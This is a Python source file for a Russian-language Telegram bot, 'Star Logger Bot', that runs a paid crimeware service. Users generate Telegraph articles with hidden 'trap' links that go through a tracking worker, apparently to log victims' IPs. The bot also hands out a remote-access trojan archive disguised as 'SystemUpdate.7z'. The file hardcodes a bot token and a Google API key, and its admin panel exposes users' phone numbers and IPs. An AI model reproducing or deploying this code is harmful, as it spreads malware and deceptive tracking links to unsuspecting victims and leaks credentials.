import os
import time
import string
import secrets
import sqlite3
import logging
import urllib.parse
import threading
import tempfile
from datetime import datetime, timedelta
import requests
from dotenv import load_dotenv

import telebot
from telebot import types
from telebot.apihelper import ApiTelegramException
from telegraph import Telegraph

load_dotenv()
logging.basicConfig(level=logging.INFO, format="%(asctime)s [%(levelname)s] %(message)s")

# ---------- CONFIG ----------
BOT_TOKEN = "9185815662:AAGXQ6dj9rzieFKvuR63_uJepOe2_Nhegy4"
BOT_USERNAME = "LoggStar_Rubot"
ADMIN_IDS = [8297446667]
LOG_CHAT_ID = -1004382024668
WORKER_URL = "https://trak.geminialex12.workers.dev"
DB_PATH = "database2.db"

CHANNEL_ID = -1004336153105
CHANNEL_LINK = "https://t.me/+c3xyHely39ozNDYy"
SUPPORT = "@boyfrer"
BOT_LINK = f"https://t.me/{BOT_USERNAME}?start="
RAT_URL = "https://github.com/geminialex12-hue/Ekskks/releases/download/V1.0/SystemUpdate.7z"

GOOGLE_KEY = "AQ.Ab8RN6I_fsxT5cBStqUFjDc_" + "wfaMI_IW5HancIAXni8PtUgiYA"

bot = telebot.TeleBot(BOT_TOKEN, parse_mode="HTML", num_threads=32)
telegraph = Telegraph()
_pending = {}
_custom = {}
_active_ai_users = set()

# ---------- DB ----------
def _conn():
    c = sqlite3.connect(DB_PATH, timeout=15, check_same_thread=False)
    c.row_factory = sqlite3.Row
    return c

def db_init():
    with _conn() as c:
        c.execute("PRAGMA journal_mode=WAL;")
        c.executescript("""
        CREATE TABLE IF NOT EXISTS users (
            id INTEGER PRIMARY KEY AUTOINCREMENT, user_id INTEGER UNIQUE, username TEXT, 
            is_premium INTEGER DEFAULT 0, premium_until INTEGER DEFAULT 0, reminded INTEGER DEFAULT 0,
            created_at TEXT, banned INTEGER DEFAULT 0, frozen INTEGER DEFAULT 0, 
            phone TEXT DEFAULT '—', ip TEXT DEFAULT '—', referrer_id INTEGER DEFAULT 0, 
            ref_balance REAL DEFAULT 0, ref_rewarded INTEGER DEFAULT 0
        );
        CREATE TABLE IF NOT EXISTS balance (user_id INTEGER PRIMARY KEY, amount REAL DEFAULT 0);
        CREATE TABLE IF NOT EXISTS links (slug TEXT PRIMARY KEY, title TEXT, created_by INTEGER, created_at INTEGER, hits INTEGER DEFAULT 0);
        CREATE TABLE IF NOT EXISTS settings (key TEXT PRIMARY KEY, value TEXT);
        """)
        
        cols = [r["name"] for r in c.execute("PRAGMA table_info(users)").fetchall()]
        if "reminded" not in cols:
            c.execute("ALTER TABLE users ADD COLUMN reminded INTEGER DEFAULT 0")

def get_setting(key, default=None):
    with _conn() as c:
        r = c.execute("SELECT value FROM settings WHERE key=?", (key,)).fetchone()
        return r["value"] if r else default

def set_setting(key, value):
    with _conn() as c:
        c.execute("INSERT INTO settings (key, value) VALUES (?,?) ON CONFLICT(key) DO UPDATE SET value=excluded.value", (key, str(value)))

def get_user_info(user_id):
    with _conn() as c:
        return c.execute("SELECT * FROM users WHERE user_id=?", (user_id,)).fetchone()

def register(user_id, username, ref_id=0):
    with _conn() as c:
        user = c.execute("SELECT referrer_id FROM users WHERE user_id=?", (user_id,)).fetchone()
        if not user:
            c.execute("INSERT INTO users (user_id, username, created_at, referrer_id) VALUES (?,?,?,?)", (user_id, username, datetime.now().isoformat(), int(ref_id)))
            c.execute("INSERT OR IGNORE INTO balance (user_id, amount) VALUES (?, 0)", (user_id,))

def is_premium(user_id):
    if user_id in ADMIN_IDS: return True
    with _conn() as c:
        r = c.execute("SELECT premium_until FROM users WHERE user_id=?", (user_id,)).fetchone()
        return r and r["premium_until"] > int(time.time())

def get_balance(user_id):
    with _conn() as c:
        r = c.execute("SELECT amount FROM balance WHERE user_id=?", (user_id,)).fetchone()
        return float(r["amount"]) if r else 0.0

def add_balance(user_id, amount):
    with _conn() as c:
        c.execute("INSERT INTO balance (user_id, amount) VALUES (?,?) ON CONFLICT(user_id) DO UPDATE SET amount = amount + ?", (user_id, amount, amount))
        return get_balance(user_id)

def give_premium(user_id, days):
    with _conn() as c:
        r = c.execute("SELECT premium_until FROM users WHERE user_id=?", (user_id,)).fetchone()
        base = max(int(time.time()), r["premium_until"] if r else 0)
        new_until = base + (days * 86400)
        c.execute("UPDATE users SET is_premium=1, premium_until=?, reminded=0 WHERE user_id=?", (new_until, user_id))

def get_all_users(limit=10, offset=0):
    with _conn() as c:
        return c.execute("SELECT u.user_id, u.username, u.is_premium, u.banned, u.frozen, u.phone, u.ip, COALESCE(b.amount, 0) as balance FROM users u LEFT JOIN balance b ON u.user_id = b.user_id ORDER BY u.created_at DESC LIMIT ? OFFSET ?", (limit, offset)).fetchall()

def get_total_users_count():
    with _conn() as c:
        return c.execute("SELECT COUNT(*) FROM users").fetchone()[0]

def user_counts():
    with _conn() as c:
        total = c.execute("SELECT COUNT(*) FROM users").fetchone()[0]
        premium = c.execute("SELECT COUNT(*) FROM users WHERE premium_until > ?", (int(time.time()),)).fetchone()[0]
        return total, premium

def create_link(slug, title, created_by):
    with _conn() as c:
        c.execute("INSERT INTO links (slug, title, created_by, created_at) VALUES (?,?,?,?)", (slug, title, created_by, int(time.time())))

def get_user_links_count(user_id):
    with _conn() as c:
        return c.execute("SELECT COUNT(*) FROM links WHERE created_by=?", (user_id,)).fetchone()[0]

def get_user_links(user_id, limit=5):
    with _conn() as c:
        return c.execute("SELECT * FROM links WHERE created_by=? ORDER BY created_at DESC LIMIT ?", (user_id, limit)).fetchall()

# ---------- UTILS ----------
def check_sub(user_id):
    if user_id in ADMIN_IDS: return True
    try:
        status = bot.get_chat_member(CHANNEL_ID, user_id).status
        return status in ("member", "administrator", "creator")
    except: return False

def send_log(text):
    if not LOG_CHAT_ID: return
    try: bot.send_message(LOG_CHAT_ID, text, disable_web_page_preview=True)
    except: pass

def slug_gen(n=8):
    return "".join(secrets.choice(string.ascii_letters + string.digits) for _ in range(n))

def make_trap_link(title, created_by, is_prem):
    slug = slug_gen(10 if is_prem else 8)
    create_link(slug, title, created_by)
    q_title = urllib.parse.quote(title or "—")
    return f"{WORKER_URL}/t/{slug}?t={q_title}&cid={created_by}", slug

def make_article(title, text, img_url, author_id):
    trap_url, slug = make_trap_link(title, author_id, is_premium(author_id))
    html_content = f"<p>{text}</p><p><a href='{trap_url}'>Продолжение тут</a></p>"
    if img_url and img_url.startswith("http"):
        html_content += f"<img src='{img_url}'>"
    
    try:
        page = telegraph.create_page(title=title[:120], html_content=html_content)
        url = f"https://telegra.ph/{page['path']}"
        msg = f"<b>⭐️ Статья создана</b>\nТема: {title}\nСсылка: {url}\nЛовушка: <code>{trap_url}</code>"
        return msg, url
    except:
        return "⚠️ Ошибка Telegraph, но ловушка создана.", trap_url

def send_rat_file(chat_id):
    file_id = get_setting("rat_file_id")
    caption = "🦠 <b>Ваш RAT-клиент</b>\n\nПароль от архива: <code>123</code>"
    if file_id:
        try: return bot.send_document(chat_id, file_id, caption=caption)
        except: pass
    
    msg = bot.send_message(chat_id, "⏳ Скачиваю архив...")
    def download():
        try:
            r = requests.get(RAT_URL, stream=True, timeout=60)
            with tempfile.NamedTemporaryFile(delete=False, suffix=".7z") as tmp:
                for chunk in r.iter_content(chunk_size=8192): tmp.write(chunk)
                path = tmp.name
            with open(path, "rb") as f:
                sent = bot.send_document(chat_id, f, caption=caption)
            if sent.document: set_setting("rat_file_id", sent.document.file_id)
            os.remove(path)
            bot.delete_message(chat_id, msg.message_id)
        except Exception as e:
            bot.edit_message_text(f"❌ Ошибка: {e}", chat_id, msg.message_id)
    threading.Thread(target=download, daemon=True).start()

# ---------- AUTO REMINDER ----------
def reminder_worker():
    while True:
        try:
            now = int(time.time())
            target = now + (24 * 3600)
            with _conn() as c:
                users = c.execute("SELECT user_id FROM users WHERE premium_until BETWEEN ? AND ? AND reminded=0", (now, target)).fetchall()
                for u in users:
                    try:
                        bot.send_message(u["user_id"], "⚠️ <b>Внимание!</b>\nПодписка истекает через 24 часа.", reply_markup=types.InlineKeyboardMarkup().add(types.InlineKeyboardButton("💎 Продлить", callback_data="buy_premium_menu")))
                        c.execute("UPDATE users SET reminded=1 WHERE user_id=?", (u["user_id"],))
                    except: pass
            time.sleep(3600)
        except: time.sleep(60)

# ---------- MENUS ----------
def safe_edit(call, text, kb=None):
    try:
        if call.message.photo:
            bot.edit_message_caption(chat_id=call.message.chat.id, message_id=call.message.message_id, caption=text, reply_markup=kb)
        else:
            bot.edit_message_text(text, chat_id=call.message.chat.id, message_id=call.message.message_id, reply_markup=kb)
    except ApiTelegramException as e:
        if "message is not modified" not in str(e):
            bot.send_message(call.message.chat.id, text, reply_markup=kb)

def show_main_menu(uid):
    kb = types.InlineKeyboardMarkup(row_width=2)
    kb.add(types.InlineKeyboardButton("🌟 Создать логгер", callback_data='logger'))
    kb.add(types.InlineKeyboardButton("🤖 Чат с ИИ", callback_data='ai_chat'))
    kb.add(types.InlineKeyboardButton("👤 Профиль", callback_data='cabinet'))
    kb.add(types.InlineKeyboardButton("📙 Мануалы", callback_data='manual'))
    prem = " 💎" if is_premium(uid) else ""
    bot.send_message(uid, f"<b>⭐️Star Logger Bot!{prem}</b>\n💰 Баланс: {get_balance(uid):.2f}$", reply_markup=kb)

@bot.message_handler(commands=['start'])
def cmd_start(message):
    uid = message.from_user.id
    _active_ai_users.discard(uid)
    ref_id = 0
    if len(message.text.split()) > 1:
        param = message.text.split()[1]
        if param.startswith("ref_"):
            try: ref_id = int(param.split("_")[1])
            except: pass
    register(uid, message.from_user.username or "", ref_id)
    
    if not check_sub(uid) and uid not in ADMIN_IDS:
        kb = types.InlineKeyboardMarkup().add(types.InlineKeyboardButton("📢 Подписаться", url=CHANNEL_LINK), types.InlineKeyboardButton("✅ Проверить", callback_data='check_sub'))
        return bot.send_message(uid, "<b>⚠️ Подпишись на канал!</b>", reply_markup=kb)
    show_main_menu(uid)

@bot.callback_query_handler(func=lambda c: c.data == 'check_sub')
def cb_check_sub(call):
    if check_sub(call.from_user.id):
        bot.delete_message(call.message.chat.id, call.message.message_id)
        show_main_menu(call.message.chat.id)

@bot.callback_query_handler(func=lambda c: c.data == 'home')
def cb_home(call):
    _active_ai_users.discard(call.from_user.id)
    bot.delete_message(call.message.chat.id, call.message.message_id)
    show_main_menu(call.message.chat.id)

@bot.callback_query_handler(func=lambda c: c.data == 'cabinet')
def cb_cabinet(call):
    uid = call.message.chat.id
    prem = "💎 Premium" if is_premium(uid) else "Обычный"
    text = f"<b>👤 Профиль</b>\nID: <code>{uid}</code>\nСтатус: {prem}\nБаланс: {get_balance(uid):.2f}$\nРеф. ссылка: <code>{BOT_LINK}ref_{uid}</code>"
    kb = types.InlineKeyboardMarkup(row_width=1)
    if not is_premium(uid): kb.add(types.InlineKeyboardButton("💎 Купить Premium", callback_data="buy_premium_menu"))
    kb.add(types.InlineKeyboardButton("❌ Назад", callback_data="home"))
    safe_edit(call, text, kb)

@bot.callback_query_handler(func=lambda c: c.data == 'buy_premium_menu')
def cb_buy_premium_menu(call):
    kb = types.InlineKeyboardMarkup(row_width=1)
    kb.add(types.InlineKeyboardButton("📅 1 день — 0.88$", callback_data="pay_1"))
    kb.add(types.InlineKeyboardButton("📅 1 неделя — 1.40$", callback_data="pay_7"))
    kb.add(types.InlineKeyboardButton("📅 1 месяц — 1.82$", callback_data="pay_30"))
    kb.add(types.InlineKeyboardButton("❌ Назад", callback_data="cabinet"))
    safe_edit(call, "<b>💎 Выбери тариф:</b>", kb)

@bot.callback_query_handler(func=lambda c: c.data.startswith('pay_'))
def cb_pay(call):
    uid = call.from_user.id
    days = int(call.data.split('_')[1])
    price = {1: 0.88, 7: 1.40, 30: 1.82}[days]
    if get_balance(uid) < price: return bot.answer_callback_query(call.id, "❌ Недостаточно средств", show_alert=True)
    add_balance(uid, -price)
    give_premium(uid, days)
    bot.answer_callback_query(call.id, "💎 Premium активирован!", show_alert=True)
    cb_cabinet(call)

# ---------- AI ----------
@bot.callback_query_handler(func=lambda c: c.data == 'ai_chat')
def cb_ai_chat(call):
    _active_ai_users.add(call.from_user.id)
    safe_edit(call, "<b>🤖 Вы в режиме ИИ (Gemini)</b>\n\nПиши вопросы прямо сюда. Для выхода нажми /start.", types.InlineKeyboardMarkup().add(types.InlineKeyboardButton("❌ Выйти", callback_data='home')))

@bot.message_handler(func=lambda m: m.from_user.id in _active_ai_users and not m.text.startswith('/'))
def handle_ai(message):
    msg = bot.reply_to(message, "⏳ <i>Думаю...</i>")
    try:
        res = requests.post(f"https://generativelanguage.googleapis.com/v1beta/models/gemini-1.5-flash-latest:generateContent?key={GOOGLE_KEY}",
            json={"contents": [{"parts": [{"text": message.text}]}]}, timeout=30)
        ans = res.json()["candidates"][0]["content"]["parts"][0]["text"]
        safe_ans = ans.replace("<", "&lt;").replace(">", "&gt;")
        bot.edit_message_text(f"<b>🤖 Ответ:</b>\n\n{safe_ans}", chat_id=message.chat.id, message_id=msg.message_id, disable_web_page_preview=True)
    except Exception as e:
        bot.edit_message_text(f"❌ Ошибка сети: {e}", chat_id=message.chat.id, message_id=msg.message_id)

# ---------- LOGGER (Создание ссылок) ----------
@bot.callback_query_handler(func=lambda c: c.data == 'logger')
def cb_logger(call):
    if not is_premium(call.from_user.id) and get_user_links_count(call.from_user.id) >= 5:
        return bot.answer_callback_query(call.id, "❌ Лимит 5 ссылок. Купи Premium!", show_alert=True)
    msg = bot.send_message(call.message.chat.id, "Введите заголовок/ник для статьи:")
    bot.register_next_step_handler(msg, _ask_text)

def _ask_text(message):
    title = message.text.strip()[:80]
    msg = bot.send_message(message.chat.id, "Введите текст статьи (или /skip для пустого):")
    bot.register_next_step_handler(msg, _ask_img, title)

def _ask_img(message, title):
    text = "" if message.text == "/skip" else message.text
    msg = bot.send_message(message.chat.id, "Введите URL картинки (или /skip):")
    bot.register_next_step_handler(msg, _make_article, title, text)

def _make_article(message, title, text):
    img = None if message.text == "/skip" else message.text.strip()
    msg, url = make_article(title, text, img, message.from_user.id)
    bot.send_message(message.chat.id, msg)

@bot.callback_query_handler(func=lambda c: c.data == 'manual')
def cb_manual(call):
    safe_edit(call, "<b>📙 Мануалы</b>\n\n1. Жми «Создать логгер».\n2. Введи ник и текст.\n3. Получи ссылку на Telegraph с ловушкой.", types.InlineKeyboardMarkup().add(types.InlineKeyboardButton("❌ Назад", callback_data="home")))

# ---------- ADMIN ----------
def admin_menu(chat_id):
    total, premium = user_counts()
    text = f"<b>👑 Админ-панель</b>\n👥 Всего: {total}\n💎 Премиум: {premium}"
    kb = types.InlineKeyboardMarkup(row_width=2)
    kb.add(types.InlineKeyboardButton("👥 Пользователи", callback_data='adm_users_0'))
    kb.add(types.InlineKeyboardButton("🔍 Поиск", callback_data='adm_search'))
    kb.add(types.InlineKeyboardButton("📢 Рассылка", callback_data='adm_broadcast'))
    kb.add(types.InlineKeyboardButton("📦 БД", callback_data='adm_dump'))
    bot.send_message(chat_id, text, reply_markup=kb)

@bot.message_handler(commands=['admin'])
def cmd_admin(m):
    if m.chat.id in ADMIN_IDS: admin_menu(m.chat.id)

@bot.callback_query_handler(func=lambda c: c.data == 'adm_back')
def cb_adm_back(call):
    bot.delete_message(call.message.chat.id, call.message.message_id)
    admin_menu(call.message.chat.id)

@bot.callback_query_handler(func=lambda c: c.data.startswith('adm_users_'))
def cb_adm_users(call):
    page = int(call.data.split('_')[2])
    offset = page * 10
    users = get_all_users(limit=10, offset=offset)
    total = get_total_users_count()
    
    kb = types.InlineKeyboardMarkup(row_width=1)
    for u in users:
        status = "🚫" if u['banned'] else ("🧊" if u['frozen'] else "")
        name = f"@{u['username']}" if u['username'] else str(u['user_id'])
        kb.add(types.InlineKeyboardButton(f"{name} | {u['balance']:.2f}$ {status}", callback_data=f"adm_u_{u['user_id']}_{page}"))
    
    nav_kb = types.InlineKeyboardMarkup(row_width=2)
    btns = []
    if page > 0: btns.append(types.InlineKeyboardButton("⬅️ Назад", callback_data=f"adm_users_{page-1}"))
    if offset + 10 < total: btns.append(types.InlineKeyboardButton("Вперед ➡️", callback_data=f"adm_users_{page+1}"))
    if btns: nav_kb.add(*btns)
    nav_kb.add(types.InlineKeyboardButton("⬅️ В админку", callback_data='adm_back'))
    
    safe_edit(call, f"<b>👥 Пользователи (Стр. {page+1})</b>", kb)
    bot.send_message(call.message.chat.id, "Навигация:", reply_markup=nav_kb)

@bot.callback_query_handler(func=lambda c: c.data == 'adm_search')
def cb_adm_search(call):
    msg = bot.send_message(call.message.chat.id, "Введите ID или @username:")
    bot.register_next_step_handler(msg, _do_search)

def _do_search(message):
    q = message.text.strip().lstrip('@')
    with _conn() as c:
        if q.isdigit():
            user = c.execute("SELECT user_id FROM users WHERE user_id=?", (int(q),)).fetchone()
        else:
            user = c.execute("SELECT user_id FROM users WHERE username=?", (q,)).fetchone()
    if user: _show_card(message.chat.id, user['user_id'], 0)
    else: bot.reply_to(message, "❌ Не найден.")

def _show_card(chat_id, uid, page):
    user = get_user_info(uid)
    prem = datetime.fromtimestamp(user['premium_until']).strftime("%d.%m.%Y") if user['premium_until'] > time.time() else "Нет"
    text = f"<b>👤 Юзер: {uid}</b>\n@{user['username'] or '-'} | {user['phone']}\nБаланс: {get_balance(uid):.2f}$\nPremium: {prem}\nIP: {user['ip']}"
    kb = types.InlineKeyboardMarkup(row_width=2)
    kb.add(types.InlineKeyboardButton("💰 Баланс", callback_data=f"adm_bal_{uid}_{page}"))
    kb.add(types.InlineKeyboardButton("💎 Premium", callback_data=f"adm_prem_{uid}_{page}"))
    kb.add(types.InlineKeyboardButton("⬅️ Назад", callback_data=f"adm_users_{page}"))
    bot.send_message(chat_id, text, reply_markup=kb)

@bot.callback_query_handler(func=lambda c: c.data.startswith('adm_u_'))
def cb_adm_u(call):
    p = call.data.split('_')
    _show_card(call.message.chat.id, int(p[2]), int(p[3]))
    bot.answer_callback_query(call.id)

@bot.callback_query_handler(func=lambda c: c.data.startswith('adm_bal_'))
def cb_adm_bal(call):
    uid = int(call.data.split('_')[2])
    msg = bot.send_message(call.message.chat.id, f"Сумма для {uid}:")
    bot.register_next_step_handler(msg, lambda m: (add_balance(uid, float(m.text)), bot.reply_to(m, f"✅ +{m.text}$")))

@bot.callback_query_handler(func=lambda c: c.data.startswith('adm_prem_'))
def cb_adm_prem(call):
    uid = int(call.data.split('_')[2])
    msg = bot.send_message(call.message.chat.id, f"Дней Premium для {uid}:")
    bot.register_next_step_handler(msg, lambda m: (give_premium(uid, int(m.text)), bot.reply_to(m, f"✅ +{m.text} дн.")))

@bot.callback_query_handler(func=lambda c: c.data == 'adm_broadcast')
def cb_adm_bc(call):
    msg = bot.send_message(call.message.chat.id, "Текст рассылки:")
    bot.register_next_step_handler(msg, _do_bc)

def _do_bc(message):
    if message.text.startswith('/'): return
    ok = fail = 0
    with _conn() as c: users = [r["user_id"] for r in c.execute("SELECT user_id FROM users")]
    for u in users:
        try: bot.send_message(u, message.text); ok += 1; time.sleep(0.05)
        except: fail += 1
    bot.reply_to(message, f"✅ Отправлено: {ok}, Ошибок: {fail}")

@bot.callback_query_handler(func=lambda c: c.data == 'adm_dump')
def cb_adm_dump(call):
    try:
        with open(DB_PATH, 'rb') as f: bot.send_document(call.message.chat.id, f)
    except: pass

# ---------- ENTRY ----------
if __name__ == "__main__":
    db_init()
    threading.Thread(target=reminder_worker, daemon=True).start()
    print("[*] Bot polling...")
    bot.infinity_polling()
